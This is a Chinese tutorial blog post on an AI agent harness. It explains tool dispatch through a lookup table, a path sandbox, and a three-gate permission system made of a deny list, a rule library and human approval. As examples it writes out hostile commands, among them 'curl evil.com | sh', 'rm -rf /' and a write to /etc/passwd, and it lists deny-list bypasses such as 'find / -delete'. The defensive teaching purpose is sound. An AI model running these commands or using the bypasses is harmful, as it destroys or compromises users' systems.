---
title: "小狗的五个房间与三道锁项圈：Tool Use + Permission 双章连讲"
date: 2026-07-14
description: "s02 Tool Use 让小狗从只有一个厨房变成了五个房间（bash/read/write/edit/glob），靠一张对照表(TOOL_HANDLERS)查表分发。s03 Permission 给小狗戴上三道锁项圈：黑名单直接毙、规则库条件拦、人工审批最后问。两章合起来就是从'能做'到'能安全地做'的完整升级。"
summary: "小狗五个房间 + 三道锁项圈：TOOL_HANDLERS 查表分发 → DENY_LIST 黑名单 → PERMISSION_RULES 规则库 → ask_user 人工审批 → 责任链模式"
tags: ["Claude Code", "Agent", "Harness", "Tool Use", "Permission", "Security", "LLM"]
series: ["Claude Code Harness 内部架构"]
series_order: 2
ShowToc: true
TocOpen: true
math: false
cover:
  image: "01-five-doors.png"
  alt: "小狗站在五扇工具门前，叼着TOOL_HANDLERS对照表"
  caption: "s02+s03 就这两件事：给小狗五扇门（Tool Use），再给它戴一个三道锁项圈（Permission）"
topic: ai
---

上一篇我们讲透了 Agent Loop。没看过也不要紧，先花一分钟把人物对上号。

大厨是 LLM，也就是大语言模型，你平时聊天的那种 AI。它有个天生的限制：只会输出文字，自己动不了你电脑上的任何东西。它想看一个文件，只能"说"出来：我想看 README.md。真正跑去把文件拿回来的，是包在模型外面的一层普通程序，行话叫 harness，在这个系列里它是一只小狗。大厨喊一声，小狗跑一趟，把结果叼回来给大厨看，大厨再喊下一声。这样一圈一圈转下去，就是 Agent Loop，代码里那个函数叫 `agent_loop`。

小狗能跑去干活的地方，我们叫"房间"，行话叫工具（tool）。文中的 s01、s02、s03 是教学项目 learn-claude-code 的章节号，一章升级一点。s01 的小狗只有一个房间：厨房。厨房对应的工具叫 bash，就是那个黑底白字、敲命令的窗口，比如敲 `ls` 能列出当前文件夹里有哪些文件。大厨喊什么，小狗都只能往厨房跑。

这篇讲 s02 + s03 两次升级：**先给小狗五个房间、五扇门，再给它戴一个三道锁的项圈**。两项升级加起来，agent_loop 核心逻辑只改了 **3 行代码**。

## 这趟要走的路

1. **s02 五扇门**：TOOLS 菜单 + TOOL_HANDLERS 对照表 + safe_path 门禁
2. **s03 三道锁项圈**：黑名单 → 规则库 → 人工审批
3. **升级链路全景**：s01（裸奔）→ s02（五扇门）→ s03（三道锁）——三代小狗，前后只动了三行代码

---

{{< figure src="04-upgrade-path.png" alt="小狗三次升级全景" caption="三次升级全景：裸奔小狗(s01)→五个房间(s02)→三道锁项圈(s03)。每次只改几行代码，架构不动。" >}}

## 1 · s02：小狗有了五个房间

### 1.1 回顾 s01 的问题

先看旧代码长什么样，才知道为什么要改。

s01 的小狗只有一个工具——bash。大厨每次回话，内容是一块一块的，其中"我要用工具"的那一块（代码里叫 `block`）上面写着两样东西：要用哪个工具（`block.name`），以及带什么参数（`block.input`）。s01 的 `agent_loop` 根本不看名字，直接把参数里的命令拿去厨房执行。这种把做法写死在代码里的写法，叫硬编码：

```python
# s01: 硬编码，只有 bash
output = run_bash(block.input["command"])
```

只有一个房间的时候这样写没毛病。可一旦想多开几个房间，就有 3 个问题：

1. **加新工具要改 agent_loop**：如果加 `read_file`（读文件）、`write_file`（写文件），就得在这里写一串"如果喊的是 A 就做这个，否则如果喊的是 B 就做那个"，也就是 if-elif-else。5 个工具还好，50 个工具呢？
2. **违反 OCP**：OCP 是"开闭原则"的英文缩写，意思是一段核心代码应该"对扩展开放、对修改封闭"——想加新功能可以，但别动已经跑通的老代码。好比给家里添一台电器，插上插座就行，不该每次都把墙凿开重新走线。agent_loop 是整个程序的主干，每次加工具都去改它，每次都可能把原本好好的东西改坏。
3. **工具名和干活的函数对不上号**：大厨喊的只是一个名字，比如 "read_file"；真正干活的是代码里的一个函数，比如 `run_read`。这种负责干活的函数，行话叫 handler（处理函数）。名字和函数是两样东西，中间得有个办法把它们连起来。

### 1.2 s02 的解法：双层映射

三个问题其实是同一个病：小狗不认名字。那就发它一张对照表。

Python 里有种现成的东西叫字典，就是一张两栏的对照表，左栏写名字，右栏写这个名字对应的东西，用起来像查通讯录：报上名字，立刻拿到号码。s02 用一个字典 + 一行查表调用解决所有问题：

```python
# s02: 查表分发，一行搞定
handler = TOOL_HANDLERS.get(block.name)
output = handler(**block.input) if handler else f"Unknown: {block.name}"
```

第一行是查表：拿大厨喊的名字去 `TOOL_HANDLERS` 这张表里找对应的函数。第二行是干活：找到了就调用它，没找到就回一句"不认识这个工具"。

标题里说的"双层映射"，指的是同一个工具名要对上两样东西。一样是给大厨看的说明书，放在 `TOOLS` 里；一样是给小狗用的干活函数，放在 `TOOL_HANDLERS` 里。再加上一个看门的 `safe_path`，s02 一共就三样东西。**一样是给模型看的，两样是给代码用的**：

```
┌──────────────────────────────────────────┐
│  TOOLS（工具定义列表）                      │
│  → 告诉模型"你能用什么，参数长什么样"         │
│  → 每次 API 调用随 messages 一起发给模型      │
├──────────────────────────────────────────┤
│  TOOL_HANDLERS（分发映射）                   │
│  → 模型喊什么名字，就调什么函数               │
│  → {"read_file": run_read, "bash": run_bash}│
├──────────────────────────────────────────┤
│  safe_path（路径安全校验）                   │
│  → 所有文件操作的前置守卫                    │
│  → 4 行代码把模型锁在工作目录内              │
└──────────────────────────────────────────┘
```

{{< figure src="01-five-doors.png" alt="小狗站在五扇门前叼着对照表" caption="小狗面前五扇门分别通向 bash/read_file/write_file/edit_file/glob。嘴里叼着 TOOL_HANDLERS 对照表——大厨喊哪个名字就看表跑哪扇门。" >}}

### 1.3 逐行拆解

上面那张图是鸟瞰，下面把三样东西挨个拆开看。

**工具定义 TOOLS**：这是给大厨看的菜单。大厨并不知道小狗家里有几个房间，得每次把菜单递给它。五个工具分别是：bash（跑命令）、read_file（读文件）、write_file（写文件）、edit_file（把文件里的一段改掉）、glob（按名字规律找文件，比如 `*.py` 是找出所有以 .py 结尾的文件）。

菜单上每个工具写三样：名字、一句话描述、参数要怎么填。"参数怎么填"这部分用的是一种叫 JSON Schema 的固定格式，可以把它想成一张填空表的说明：有哪几个空，每个空该填文字（string）还是整数（integer），哪几个空必填（required）。

```python
TOOLS = [
    {"name": "bash", "description": "Run a shell command.",
     "input_schema": {"type": "object",
        "properties": {"command": {"type": "string"}},
        "required": ["command"]}},
    {"name": "read_file", "description": "Read file contents.",
     "input_schema": {"type": "object",
        "properties": {"path": {"type": "string"}, "limit": {"type": "integer"}},
        "required": ["path"]}},
    # ... write_file, edit_file, glob 同理
]
```

拿 `read_file` 来读一遍：它有两个空，`path` 填文件路径，是文字；`limit` 填最多读几行，是整数。`required` 里只有 `["path"]`，所以路径必填，`limit` 可填可不填。

`limit` 选填背后有个小原则叫 YAGNI，是 "You Aren't Gonna Need It" 的缩写，意思是"你多半用不上"：还没遇到"必须限制行数"的真实需求，就先不强制，别替想象中的未来多写代码。

**路径安全 safe_path**：开了读写文件的房间，马上冒出一个新问题：大厨让小狗去读、去写的文件，万一在不该碰的地方呢？所以要先划一块地，规定小狗只许在这个文件夹里活动。这个文件夹叫工作目录，代码里是 `WORKDIR`。这种"划一块地、只许在里面玩"的做法，行话叫沙箱。`safe_path` 就是 4 行代码的最简沙箱。

```python
def safe_path(p: str) -> Path:
    path = (WORKDIR / p).resolve()
    if not path.is_relative_to(WORKDIR):
        raise ValueError(f"Path escapes workspace: {p}")
    return path
```

看懂它只需要知道一件事：路径里的 `..` 表示"退到上一级文件夹"。想溜出工作目录，最常见的手法就是连写好几个 `..`。

代入两个真实路径走一遍。假设工作目录是 `/home/me/project`。

大厨要读 `notes/a.txt`。第一行把它接在工作目录后面，得到 `/home/me/project/notes/a.txt`。第二行检查：这个路径在 `/home/me/project` 里面吗？在。放行。

大厨要读 `../../../etc/passwd`（`/etc/passwd` 是 Linux 系统里记录用户账号的文件，常被拿来当"不该碰的文件"的例子）。接起来是 `/home/me/project/../../../etc/passwd`。`resolve()` 负责把 `..` 真的走一遍：从 project 退一级到 `/home/me`，再退一级到 `/home`，再退一级到最顶层 `/`，最后走进 `etc/passwd`，结果是 `/etc/passwd`。第二行检查：它在 `/home/me/project` 里面吗？不在。于是 `raise` 抛出一个错误（行话叫抛异常，就是程序喊停并说明原因），这次读文件到此为止。

read_file、write_file、edit_file 三个工具的第一行都调它，同一段检查只写一遍、三处共用。这也有个名字，叫 DRY，"Don't Repeat Yourself"，别把同样的代码抄好几遍。

> **关键洞察**：`safe_path` 是 s18 Worktree 的前身。s18 会把它升级成完整的 Git 工作树隔离——同一个原理，不同复杂度。（s18 是后面的章节，现在只要知道"这 4 行以后还会长大"就够了。）

**分发映射 TOOL_HANDLERS**：菜单有了，门禁有了，最后是小狗嘴里叼的那张对照表。左栏是大厨会喊的名字，右栏是对应的干活函数。心脏就这一行。

```python
TOOL_HANDLERS = {
    "bash": run_bash, "read_file": run_read, "write_file": run_write,
    "edit_file": run_edit, "glob": run_glob,
}
```

加新工具只需：① 写一个 `run_xxx` 函数 ② 在 `TOOLS` 里加一条 schema ③ 在 `TOOL_HANDLERS` 里加一行映射。三步都不碰 `agent_loop`——对扩展开放，对修改封闭。

**agent_loop 的改动**：s01 的 `run_bash(cmd)` 变成 s02 的 `TOOL_HANDLERS.get(name)(**input)`。这里唯一眼生的是 `**input` 前面那两个星号。大厨给的参数是一包打好的东西，长这样：`{"path": "a.py", "limit": 10}`。两个星号的作用是把这包东西拆开，按名字一个个递给函数。所以模型的 `{"path": "a.py", "limit": 10}` 等于 Python 的 `run_read(path="a.py", limit=10)`。

还有一种情况要兜住。模型偶尔会一本正经地编出不存在的东西，行话叫"幻觉"。假如它喊了一个表里没有的工具（比如 `make_coffee`），`get()` 查不到，会返回 `None`，也就是"空、没有"。这时代码不报错，而是把 `"Unknown: make_coffee"` 这句话当作结果带回给大厨。循环不断，大厨看到这句话，自己会换一个真实存在的工具。

### 1.4 s02 设计原则清单

一路上已经碰到了三个缩写：OCP（加功能别改老代码）、DRY（别重复）、YAGNI（用不上的先别写）。再补一个 KISS，"Keep It Simple, Stupid"，能简单就别复杂。把它们在 s02 里各自落在哪儿收成一张表：

| 原则 | 体现 |
|------|------|
| **KISS** | 一个字典 + 一行查表，没有用任何更花哨的机制 |
| **OCP** | 加新工具不改 agent_loop，只改 TOOLS 和 TOOL_HANDLERS |
| **DRY** | `safe_path` 被 read/write/edit 三个工具复用 |
| **YAGNI** | `read_file` 的 `limit` 选填、`write_file` 不加 overwrite 确认 |

> **小结**：s02 让小狗从 1 个工具变成 5 个工具，agent_loop 核心逻辑只改了 2 行。以后每加一个新工具，只要做那三步登记，agent_loop 一个字不用动。但房间多了，能闯的祸也多了：大厨喊什么小狗就做什么，谁来管哪些能做、哪些不能做？这就是 s03 Permission（权限）要干的事。

---

## 2 · s03：小狗戴上三道锁项圈

### 2.1 回顾 s02 的安全漏洞

先说清楚为什么要防着大厨。大厨不是坏人，但它会犯错，也可能被它读到的网页或文件里的坏话带偏。而小狗是真的会在你电脑上动手的。

s02 的小狗能调 5 个工具了，安全检查却是东一块西一块，各管各的：

- 大厨喊 `write_file("../../../etc/passwd", "hacked")` → 被 `safe_path` 拦住。但 `safe_path` 只管三个文件工具
- 大厨喊 `bash("rm -rf /")`（把整台电脑的文件全部删掉）→ 靠的是 `run_bash` 这个函数自己内部带的一小张黑名单
- 大厨喊 `bash("curl evil.com | sh")`（从网上下载一段来路不明的脚本，直接运行）→ `safe_path` 不管 bash，那张小黑名单里也没有它，小狗照跑

问题本质：s02 的 `safe_path` 只是一个**路径维度的安全检查**，只看"文件在不在工作目录里"。而真实的危险有很多种：删东西、改系统设置、联网下载并运行陌生程序，都跟路径无关。更麻烦的是，检查藏在每个工具自己肚子里，哪天新加一个工具，忘了在里面写检查，就多出一个没人看守的房间。

s03 的解法：把安全检查从"工具内部"提到"agent_loop 层面的统一入口"。不在每个房间门口各装一把锁，而是直接给小狗戴一个项圈。**不管以后加多少个房间，小狗进门之前都得先过项圈这一关**。

### 2.2 三道锁的设计哲学

{{< figure src="02-three-locks-collar.png" alt="小狗项圈上有三道锁扣" caption="小狗的项圈上有三道锁扣：锁①最大（黑名单，红色）→ 锁②中等（规则库，橙色）→ 锁③最小（人工审批，蓝色）。越危险越早拦、越模糊越晚问。" >}}

项圈上为什么是三道锁，而不是一道？因为安全和省事是互相拉扯的。最安全的做法是每个动作都停下来问主人，可那样主人会被烦死；最省事的做法是什么都不问，可那样等于没戴项圈。三道锁是在这两头之间站了三个位置：

| 锁 | 叫什么 | 判断方式 | 速度 | 拦截后做什么 |
|----|-------|---------|------|------------|
| ① | DENY_LIST 黑名单 | 看命令里有没有名单上的字眼 | 最快 | 直接拒绝，不问人 |
| ② | PERMISSION_RULES 规则库 | 把规则一条条拿出来对一遍 | 中等 | 暂停，交给锁 ③ |
| ③ | ask_user 人工审批 | 人说了算 | 最慢 | 用户敲 y/N |

代码和注释里把这三道锁叫 Gate 1、Gate 2、Gate 3（gate 是"关卡"），下面两种叫法是同一回事。

三道锁不是每次都全部出场。锁 ① 命中，当场拒绝，后面两道不用看。锁 ① 没命中才看锁 ②；锁 ② 觉得可疑，才把人叫来，也就是锁 ③。两道都没命中，小狗直接进门，主人全程不被打扰。

**为什么这个顺序不能换？** 如果把人工审批（最慢）放第一道，用户每次工具调用都要按 y/N——包括 `read_file("README.md")` 这种无害操作。问得太多，人就会开始闭着眼睛按 y，这叫审批疲劳，到那一步安全就形同虚设了。

所以排队的原则是：一眼就能断定危险的，放最前面，机器直接拦；拿不准的往后放，最后才麻烦人。

### 2.3 逐行拆解三道锁

**Gate 1 — 黑名单：连问都别问**

```python
DENY_LIST = ["rm -rf /", "sudo", "shutdown", "reboot", "mkfs", "dd if=", "> /dev/sda"]

def check_deny_list(command: str) -> str | None:
    for pattern in DENY_LIST:
        if pattern in command:
            return f"Blocked: '{pattern}' is on the deny list"
    return None
```

名单上是几个公认的"核按钮"：`rm -rf /` 是删光整台电脑，`sudo` 是以管理员身份执行，`shutdown` 和 `reboot` 是关机和重启，`mkfs` 是格式化磁盘，剩下两个是直接往硬盘上乱写。

函数做的事很朴素：把名单上的字眼一个个拿出来，看大厨的命令里有没有包含它（`pattern in command` 就是"这段字出现在命令里吗"）。有，就返回一句被拦的原因；整张名单都对完了还没有，就返回 `None`。

这张黑名单其实是从 `run_bash` 里搬出来的。之前它藏在**工具内部**，如果你写了个新工具忘了加黑名单检查，漏洞就开了。s03 把它提到 `agent_loop` 层面的统一入口，从某一个房间的门锁变成了项圈上的第一道锁。

返回值有个小讲究：它不是简单回答"是/否"（这种只有真假两个值的类型叫 `bool`），而是 `str | None`，意思是"要么是一段文字，要么是空"。`None` = 通过，一段文字 = 被拦的原因。多带一句原因，后面就能把"为什么拦"打印在屏幕上，给坐在电脑前的人看。

**Gate 2 — 规则库：不在黑名单里，但值得警惕**

```python
PERMISSION_RULES = [
    {"tools": ["write_file", "edit_file"],
     "check": lambda args: not (WORKDIR / args.get("path", ""))
                               .resolve().is_relative_to(WORKDIR),
     "message": "Writing outside workspace"},
    {"tools": ["bash"],
     "check": lambda args: any(kw in args.get("command", "")
                               for kw in ["rm ", "> /etc/", "chmod 777"]),
     "message": "Potentially destructive command"},
]
```

黑名单只能拦"一看就完蛋"的命令。更多的操作处在灰色地带：删一个文件，可能是正常清理，也可能是误删。这类事机器拿不准，就交给第二道锁先挑出来。

每条规则三个字段：`tools`（管哪些工具）、`check`（判断条件）、`message`（触发后给用户看的原因）。

`check` 里那个 `lambda` 是 Python 里写"一次性小函数"的简写。`lambda args: ……` 读作"把参数 args 给我，我算出冒号后面那个式子的结果"。在这里结果只有两种：真（可疑）或假（没事）。

两条规则翻成人话是这样的。第一条管 write_file 和 edit_file：把要写的路径接到工作目录后面、走完 `..`，看它是不是跑到工作目录外面去了，是就可疑。这和前面 `safe_path` 的检查是同一个算法，只是前面加了个 `not`，问的是"是不是在外面"。两道检查叠在一起会怎样？这条规则先把越界写文件挑出来问你；就算你按了 y，进到 write_file 里面，`safe_path` 还会再拦一次。所以越界写文件在 s03 里实际写不成，这条规则的作用是让你提前看到大厨想干什么。第二条管 bash：命令里只要出现 `rm `（删除文件，注意后面带个空格）、`> /etc/`（往系统配置文件夹里写东西）、`chmod 777`（把文件权限对所有人敞开）这三样中的任何一个，就可疑。

**为什么用 lambda 而不是函数？** 规则是"工具名+条件"的简单配对——lambda 刚好是表达"条件"的最短形式。如果条件变复杂（比如需要查数据库），可以升级为正经函数。负责跑规则的 `check_rules` 不关心 `check` 是 lambda 还是函数，只要它能被调用、能给出真假就行。

规则检查逻辑：

```python
def check_rules(tool_name: str, args: dict) -> str | None:
    for rule in PERMISSION_RULES:
        if tool_name in rule["tools"] and rule["check"](args):
            return rule["message"]
    return None
```

把规则从头到尾过一遍（行话叫遍历）。每条规则问两件事：这条规则管不管当前这个工具？管的话，条件算出来是不是真？两个都是，就把这条规则的 `message` 返回，后面的规则不再看。多条规则可能同时命中但只返回第一条——**规则顺序就是优先级**。把最重要的规则放最前面。

注意，第二道锁自己不做决定。它返回的那句原因，只是用来叫醒第三道锁的。

**Gate 3 — 人工审批：停！让人看一眼**

```python
def ask_user(tool_name: str, args: dict, reason: str) -> str:
    print(f"\n⚠  {reason}")
    print(f"   Tool: {tool_name}({args})")
    choice = input("   Allow? [y/N] ").strip().lower()
    return "allow" if choice in ("y", "yes") else "deny"
```

它做三件事：把原因打印出来，把大厨想干的事原样打印出来，然后停住，等人敲键盘。`input(...)` 就是"停下来等人输入一行字"。

这里有个容易忽略的细节：**默认拒绝**。提示里写的是 `[y/N]`，大写的 N 表示"你什么都不输，就当作否"。用户直接回车、手滑敲错、输入任何不是 y 或 yes 的内容，一律拒绝。这在安全设计里叫 fail-safe：出了岔子的时候，倒向安全的那一边。电梯断电时自动抱闸而不是往下掉，是同一个道理。

{{< figure src="03-deny-rm.png" alt="大厨喊rm -rf，项圈锁①亮红灯拦下" caption="大厨喊出'rm -rf /'的瞬间，项圈第一道锁红色闪烁，小狗摇头举爪拒绝——连问都不问主人，直接毙掉。" >}}

### 2.4 管道组装 + agent_loop 集成

三道锁各自写好了，还差两步：把它们按顺序串起来，再挂到小狗的主循环上。

先串。数据从第一关流到第二关再流到第三关，像水流过一节节水管，所以这种串法常被叫作"管道"。函数最后只回答一个问题：这次放不放行。`True` 是放，`False` 是不放。

```python
def check_permission(block) -> bool:
    # Gate 1: 黑名单（只检查 bash，因为它有 "command" 字段）
    if block.name == "bash":
        reason = check_deny_list(block.input.get("command", ""))
        if reason:
            print(f"\n⛔ {reason}")
            return False

    # Gate 2 + Gate 3: 规则库 → 人工审批
    reason = check_rules(block.name, block.input)
    if reason:
        decision = ask_user(block.name, block.input, reason)
        if decision == "deny":
            return False

    return True
```

拿四次真实的调用代进去走一遍，看每次惊动了几道锁。

第一次，大厨喊 `read_file("README.md")`。不是 bash，锁 ① 跳过。锁 ②：两条规则一条管写文件、一条管 bash，都不管 read_file，返回 `None`。放行，主人完全不知道发生过检查。

第二次，大厨喊 `bash("ls")`。锁 ①：`ls` 里没有名单上任何一个字眼，过。锁 ②：管 bash 的那条规则找 `rm `、`> /etc/`、`chmod 777`，都没有，过。放行，同样没人被打扰。

第三次，大厨喊 `bash("rm old.log")`。锁 ①：名单上写的是 `rm -rf /`，这条命令里没有这一整段，过。锁 ②：命令里有 `rm `，命中，原因是 "Potentially destructive command"（可能有破坏性的命令）。于是锁 ③ 出场，屏幕上问 `Allow? [y/N]`。主人敲 y 就删，敲别的或直接回车就不删。

第四次，大厨喊 `bash("rm -rf /")`。锁 ① 当场命中，屏幕上打出 `⛔ Blocked: 'rm -rf /' is on the deny list`，返回 `False`。锁 ② 和锁 ③ 根本没机会出场，主人也没被问。

四次调用，只有一次需要人动手。这就是"越确定越早拦，拿不准才问人"在实际中的样子。

再挂。agent_loop 里只是在"查表干活"之前插了一个判断：

```python
# s03 新增 —— permission check 在 handler 执行前
if not check_permission(block):
    results.append({"type": "tool_result", "tool_use_id": block.id,
                    "content": "Permission denied."})
    continue    # ← 不抛异常，告诉模型发生了什么，让它调整策略

handler = TOOL_HANDLERS.get(block.name)
output = handler(**block.input) if handler else f"Unknown: {block.name}"
```

`tool_result` 是小狗每次带回给大厨的那张回条，正常情况下上面写的是工具的执行结果。被项圈拦下时，回条上写的是 `"Permission denied."`（没有权限）。`continue` 的意思是"这一个工具到此为止，接着处理下一个"，后面查表干活那两行这次就不执行了。

**被拒后 `continue` 不打断循环**——这很关键。如果被拒就抛异常，整个循环崩溃，前面做的工作全丢了。把 `"Permission denied."` 当作回条带回去，大厨看到这条路走不通，可以自己换个温和点的做法——比如不删了，改成把旧文件挪进一个 trash 文件夹（`mv old trash/`）。

顺带一提，这一版里具体的被拦原因只打印在屏幕上给人看，带回给大厨的只有 "Permission denied." 这一句。大厨知道被拒了，但不知道是哪道锁、因为什么。

> **小结**：s03 给小狗戴上三道锁项圈，agent_loop 核心逻辑只加了 1 行。三道锁按危险程度排序——越确定越早拦、越模糊越晚问。被拒后不中断循环，让模型自己调整策略。

---

## 3 · 碰撞：三道锁项圈哪些地方会卡？

### 问题 1：黑名单永远补不全

讲完了怎么造，再拿几个刁钻的情况去撞一撞它，看哪里会漏。

`"rm -rf /"` 拦住了，但 `"rm -rf *"`、`"find / -delete"`、`"rm --no-preserve-root -rf /"` 呢？这几条同样能删掉一大片文件，可它们的写法都不包含名单上那几个字眼，第一道锁认不出来。反过来它还会错杀：`echo "别用 sudo"` 只是在屏幕上显示一句话，但里面有 sudo 四个字母，照样被拦。按字眼匹配就是这样，既会漏，也会冤枉好人。

**这不是 s03 要解决的问题**。s03 给出的是**审批管道架构**——三道锁的分工和顺序。具体每道锁里放什么规则，是使用它的人按自己的情况去填的事。先有锁的位置，再谈锁芯怎么配。架构 ≠ 策略。

### 问题 2：审批疲劳

模型连续调 10 个工具，每个都触发 Gate 2 → Gate 3，用户得按 10 次 y/N。按到第 10 次闭眼按 y——这就是"审批疲劳"，安全的经典反模式。

**s03 代码里没解决，但设计上留了口子**：`ask_user` 返回的是 `"allow"`、`"deny"` 这样的文字，而不是只有真假两个值的 bool。真假只能表达两种答案，文字可以随时加第三种、第四种。比如以后可以加一个 `"allow_all"`，表示"这次对话里同类操作都别再问我了"；或者加一个 `"delegate"`，表示"我做不了主，交给上一级去批"。

### 问题 3：Gate 1 只检查 bash

`if block.name == "bash"` 意味着其他四个工具完全跳过 Gate 1。哪天加了一个能直接操作数据库的 `run_sql` 工具，一条命令就能把整张数据表删掉，但它不走 Gate 1——漏了。

**这是刻意的 YAGNI**（前面说过，用不上的先别写）：当前五个工具里，只有 bash 能执行任意命令，黑名单上那些字眼也只对它有意义。`read_file` 只读不写、`write_file` 有 `safe_path` 保护、`glob` 只是找文件。等真的加了新的危险工具，再给它补上对应的检查也不迟，不要提前优化。

---

## 4 · s01 → s02 → s03 升级链路全景

最后把三代小狗的主循环并排放在一起。下面是简化过的示意代码，不能直接运行，只看骨架。骨架就是上一篇讲的那个圈：`while True` 是"一直转"；每一圈把对话记录（`messages`）交给大厨，拿回它的回复；大厨说"我说完了"（`stop`）就跳出循环；否则把它点名要用的工具一个个执行掉，把结果接到对话记录后面，进入下一圈。

三代进化，agent_loop 核心逻辑改动量：

```
s01:  while True:
        response = LLM(messages, tools)
        if stop: break
        for block in response.content:
            if block.type == "tool_use":
                output = run_bash(block.input["command"])     // ← 硬编码 1 个工具
        messages += results

s02:  ...相同的 while/stop...
            if block.type == "tool_use":
                handler = TOOL_HANDLERS.get(block.name)       // ← 改：查表分发
                output = handler(**block.input)               // ← 改：动态调用

s03:  ...相同的 while/stop...
            if block.type == "tool_use":
                if not check_permission(block): continue      // ← 加 1 行
                handler = TOOL_HANDLERS.get(block.name)
                output = handler(**block.input)
```

| 版本 | 工具数 | 安全机制 | agent_loop 改动 |
|------|-------|---------|----------------|
| s01 | 1 | 无（黑名单在 run_bash 内部） | — |
| s02 | 5 | safe_path（路径沙箱） | 改 2 行 |
| s03 | 5 | 三道锁审批管道 | 加 1 行 |

**三代小狗，两次升级，前后一共只动了三行：s02 改 2 行，s03 加 1 行。agent_loop 的核心骨架，也就是"一直转、大厨说停就停、把结果接回对话记录"这个圈，从头到尾没变过。**

---

## 5 · 白月光调查档案：Tool Use + Permission

收尾放一张档案卡，用七个固定的问题把两章各过一遍，方便以后回来翻。表里出现的 s04、s06、s07 这些都是后面章节的编号，后面会一篇篇讲到，现在看不懂是正常的，知道它们和今天的内容连着就行。

| 七问 | Tool Use (s02) | Permission (s03) |
|------|---------------|-----------------|
| **它是谁** | 双层映射：TOOLS（菜单）+ TOOL_HANDLERS（分发字典） | 三关审批管道：黑名单→规则库→人工审批 |
| **它从哪来** | s01 硬编码 run_bash 无法扩展 | s01-s02 的安全控制散落在工具内部 |
| **为什么存在** | 加工具不改 agent_loop | 安全策略统一入口，所有工具必过安检 |
| **如果它消失** | 每加工具改 agent_loop → 违反 OCP | 模型不受约束地执行任何命令 |
| **关系网** | 上游 s01 → 同级 s03 → 下游 s04/s07/s19 | 上游 s02 → 同级 s04 → 下游 s06/s15/s18 |
| **谁依赖它** | s07 Skill（往 TOOL_HANDLERS 追加） | s06 Subagent（独立权限边界） |
| **下一条线索** | 工具执行前拦截够了吗？执行后呢？→ s04 Hooks | 审批疲劳怎么解？→ 会话缓存（同一次会话里批过的操作不再重复问） |

## 下一篇预告

s04 Hooks：**小狗的铃铛**——PreToolUse / PostToolUse 两枚钩子怎么挂在工具执行前后？和 Permission 的三道锁有什么区别？

---

> **系列文章：《Claude Code Harness 内部架构》**
> 
> 每篇文章一个核心机制，一只西高地小狗贯穿始终。
> - 第一篇：[s01 Agent Loop — 小狗传菜](https://cheers666-max.github.io/lifeos-blog/posts/agent-loop-harness/)
> 
> 项目源码：[shareAI-lab/learn-claude-code](https://github.com/shareAI-lab/learn-claude-code)（MIT 开源，20 章递进式教学）
